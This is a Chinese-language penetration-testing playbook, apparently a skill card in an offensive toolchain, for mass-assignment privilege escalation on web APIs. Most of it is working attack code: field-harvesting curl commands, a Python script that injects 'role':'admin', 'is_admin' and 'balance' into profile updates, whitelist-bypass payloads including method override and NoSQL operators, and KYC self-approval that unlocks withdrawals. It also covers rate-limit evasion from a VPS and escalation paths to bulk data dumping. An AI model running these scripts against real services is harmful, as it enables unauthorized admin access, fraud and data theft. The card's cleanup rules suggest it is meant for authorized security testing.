---
name: mass-assignment-role
aliases: ["注册接口试role能不能写进去", "资料更新塞个status试试", "多传字段读完看生效没", "balance字段能不能改成大数"]
description: >-
  批量赋值提权工序卡。触发：注册、资料更新、审批提交、KYC、工单类接口可写，
  想往里塞 role/is_admin/status/balance/tenant。产出：逐字段回灌矩阵 + 读回对差证据 + 是否真生效。
group: authz
chain_stage: ② 互联网资产权限·参数绑定
absorbed:
  - api-method-gate-triage
  - role 字段回灌
version: 1.0.0
---

# 批量赋值提权（mass assignment / role 回灌）

## 一、触发信号

- 有注册/邀请接口，或 `PATCH /user/profile`、`PUT /users/me` 一类更新接口。
- 提交体是整对象（`User.create(req.body)` 风格），前端只发少数几个字段。
- 有审批类创建接口（KYC、实名、工单、提现申请、开户），body 里可能带 `status / audit_status / real_name_state`。
- OpenAPI schema 里字段比前端实际发的多（服务端 DTO 遗留）。
- 已确认目标用 ORM 自动绑定（Laravel `$fillable`、Rails `permit`、DRF serializer、FastAPI Pydantic `extra=allow`、Node `Object.assign`）。

## 二、判据（提交成功不算，读回变了才算）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `mass-confirmed` | 特权字段**读回确实变了**且**真的生效**：能用新角色/状态打到原本 403 的端点，或审批态跳到已通过而下游流程解锁（提现不再要求审核）。只改自己账号的角色不算提权分 | 端点 + 字段名 + 修改前后 GET 的字段值 + 生效验证 |
| `mass-unverified` | 提交回 200 但读回值没变（DTO 白名单吞掉），或变化只在本次响应里（视图回显） | 记「字段被过滤」 |
| `mass-hint` | 422/400 指名了字段（`unknown field`、`字段不能为空`、`loc:["body","role"]`），说明框架确实在绑字段 | 记报错原文与推断的字段名 |
| `false-positive` | 提交后自己给自己加了权限（自建账号/自建角色，`self_created`）；字段只是前端本地 state；需要二次审批才算数；角色名变了但权限判定读的是另一张表 | 记排除原因 |

硬门槛：**一次只改一个字段，每变体一个干净账号**。打包提交分不清谁被过滤；重复用同一账号会撞「已有记录」，看起来测了全部其实只测了第一个。

## 三、命令

### 3.1 字段全集（三处取并集，别凭感觉列 5 个）

```bash
export T=<TARGET>; export TL=<LOW_TOKEN>
mkdir -p dump
# ① OpenAPI 全部属性名
curl -s "$T/openapi.json" | jq -r '.components.schemas|..|objects|select(has("properties"))|.properties|keys[]' \
  | sort -u > dump/fields.txt
# ② 前端 bundle 里出现过的字段字面量
grep -oE '"(role|is_?admin|level|grade|vip|status|audit_?status|balance|credit|score|verified|tenant_?id|org_?id|permissions?|authority_?id|type)"' dump/app.js \
  | tr -d '"' | sort -u >> dump/fields.txt
# ③ 报错文案里露出来的字段名
for k in role isAdmin admin permissions status balance; do
  curl -s -X POST -H "Authorization: Bearer $TL" -H 'Content-Type: application/json' \
    -d "{$k:null}" "$T/api/user/profile" | head -c 120; echo "  <- $k"
done
sort -u dump/fields.txt -o dump/fields.txt; wc -l dump/fields.txt
```

### 3.2 逐字段回灌 + 读回对差（one-at-a-time，脚本自建账号保证干净）

```bash
python3 - <<'PY'
import os, json, urllib.request, urllib.error
T = os.environ['T']; TOK = os.environ['TL']
fields = [l.strip() for l in open('dump/fields.txt') if l.strip()]
def call(method, path, payload=None, tok=TOK):
    req = urllib.request.Request(T + path, method=method,
        data=json.dumps(payload).encode() if payload is not None else None,
        headers={'Content-Type': 'application/json', 'Authorization': 'Bearer ' + tok})
    try:
        r = urllib.request.urlopen(req, timeout=10); return r.status, r.read()
    except urllib.error.HTTPError as e: return e.code, e.read()
    except Exception as e: return 0, str(e)[:60].encode()
vals = {'role':'admin','is_admin':True,'isAdmin':True,'level':99,'grade':9,
        'status':1,'audit_status':'approved','verified':True,'balance':1000000,
        'permissions':['*'],'authority_id':1,'type':'admin','vip':True}
for f in fields:
    if f not in vals: continue
    before = call('GET', '/api/user/profile')[1]
    code, body = call('PATCH', '/api/user/profile', {f: vals[f]})
    after = call('GET', '/api/user/profile')[1]
    try:
        a, b = json.loads(before), json.loads(after)
        changed = [k for k in b if k in a and a[k] != b[k]]
    except Exception: changed = ['<non-json>']
    print(f'{f:16} submit={code} {len(body):>5}B  changed={changed}')
PY
```

读法：`changed` 里出现提交的字段 = 服务端真绑了；`submit=200` 但 `changed=[]` = 白名单挡住（`mass-unverified`）；`changed` 里只有 `updated_at` = 也是被挡。

### 3.3 白名单绕过矩阵（挡了一次不代表挡得住全部）

```bash
B="$T/api/user/profile"; J='-H Content-Type:application/json'; H="Authorization: Bearer $TL"
for p in \
  '{"role":"admin"}' \
  '{"Role":"admin"}' \
  '{"ROLE":"admin"}' \
  '{"user":{"role":"admin"}}' \
  '{"profile":{"role":"admin"}}' \
  '{"roles":["admin"]}' \
  '{"role[]":"admin"}' \
  '{"is_admin":"1"}' \
  '{"isAdmin":"true"}' \
  '{"role":"admin","role":"user"}' \
  '{"role":{"$ne":null}}' ; do
  printf '%-34s ' "$p"
  curl -s -o /dev/null -w '%{http_code} %{size_download}B\n' -X PATCH -H "$H" $J -d "$p" "$B"
done
curl -s -X POST -H "$H" $J -d 'role=admin&_method=PATCH' "$B" -o /dev/null -w 'form+_method=%{http_code}\n'
```

高价值变体：嵌套对象（`user.role`、`profile.role`）、数组化（`roles[]`、`role[]`）、重复键（后者覆盖前者，绕掉单键校验）、`__proto__` / `constructor.prototype`（Node）、`_method` 覆盖、表单 vs JSON 混用、PATCH 换成 PUT（全量更新更容易绑字段）。

### 3.4 方法矩阵（同一个路径换方法，写面宽度会变）

```bash
for m in GET POST PUT PATCH OPTIONS; do
  printf '%-8s ' $m
  curl -s -o /dev/null -w '%{http_code} %{size_download}B\n' -X $m -H "Authorization: Bearer $TL" \
    -H 'Content-Type: application/json' -H 'X-HTTP-Method-Override: PUT' -d '{"role":"admin"}' \
    "$T/api/user/profile"
done
```

判读：`PUT/PATCH` 200 而 `POST` 回固定业务错 = 方法级闸门（不是 WAF、不是 IP）；`OPTIONS` 回 `Allow` 顺带白送允许的方法集合。方法不符合时有些框架回 JSON 405 并带路由名（`The GET method is not supported for route …`），**方法检查常跑在 IP/鉴权中间件之前**，可当路由存在性探针。

### 3.5 审批类自批（status 回灌，必须读回记录本体）

```bash
curl -s -X POST -H "Authorization: Bearer $TL" -H 'Content-Type: application/json' \
  -d '{"real_name":"tgs-<RAND>","id_no":"110101199001011234","status":"approved","audit_status":"approved"}' \
  "$T/api/kyc/submit" | jq '.'
curl -s -H "Authorization: Bearer $TL" "$T/api/kyc/detail" | jq '{status,audit_status}'
# 生效验证：再调一次受下游闸门保护的流程，看是否跳过「请先完成实名」
curl -s -X POST -H "Authorization: Bearer $TL" -H 'Content-Type: application/json' -d '{}' "$T/api/withdraw/apply" | head -c 200; echo
```

回调/外连类字段用 `<COLLAB>` 收码，确认服务端在保存后真的外连（保存字符串 ≠ SSRF）；批量变体跑在 `<VPS>` 上以固定频率发，避免同一出口连打触发限速。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 注册时 `role=admin` 生效 | 用新票打管理面 | `bfla-vertical` |
| 审批态可自批（KYC/提现/开户解锁） | 走下游业务面取数据 | `api-bulk-dump` |
| 可写 `tenant_id/org_id` | 跨租户 | `tenant-isolation` |
| 可写 `balance/credit` | 只读验证余额变动，不做资金操作 | `score-coverage`（数据/资金面口径） |
| 可写他人 `id/user_id` | 对象级越权 | `idor-bola` |
| 字段全被过滤 | 转方法矩阵与闸门 | `api-method-gate-triage` 手法 / `admin-panel-gate` |

## 五、常见假阴性

1. **打包提交十个字段**：分不清谁被过滤。字段名一次一个。
2. **同一账号重复提交**：审批类是一账号一记录，第二次回「已有记录」，循环看似跑完其实只测了第一个变体——每个字段注册一个新账号，并确认返回记录 id 变了。
3. **`200 提交成功` 当已生效**：DTO 白名单收下又丢掉，响应照样 200。必须再 GET 一次记录本体看存的什么。
4. **改密类写入吊销了全部活 token**：之后每个请求回 `403 令牌已失效`，会被误读成「鉴权坏了/白名单关了」。每次凭据类写入后重新登录，并先复验一个已知可用端点再解释后续 403。
5. **靠猜字段名**：让校验阶梯自己报（`oldPassword 不能为空` → `confirmPassword` → …），一请求只改一个字段看文案往哪走。
6. **只测 JSON**：表单 + `_method=PATCH` 这条路常常绕开 JSON 层的字段黑名单。

## 六、清理与留痕

- 每变体建一个标记账号（`tgs-<RAND>@<MAIL_DOMAIN>`），测完删除或停用；角色改回原值并读回确认。
- 审批/实名类只提交一次、只写标记假数据，不碰真实用户记录。
- 资金字段只读验证，不发起任何提现、划转、下单。
- 落库写清：端点、方法、原始请求体、读回字段前后值、生效验证用的下游请求与回显。
- 矩阵结果落 `evidence/mass-matrix.tsv`（字段/变体/提交码/读回变化）。

## 七、与相邻卡分工

- `bfla-vertical`：不塞字段，直接换端点/角色打管理面。
- `idor-bola`：靠换对象 id，不靠字段。
- `tenant-isolation`：`tenant_id` 回灌只是它的四条轴之一，隔离结论归它。
- `admin-panel-gate`：全局「非 GET 一律回同一句业务错」的闸门分析，含方法矩阵与白名单发现。
- `admin-console-postauth`：进后台之后的写点收割（上传/SQL/命令）。
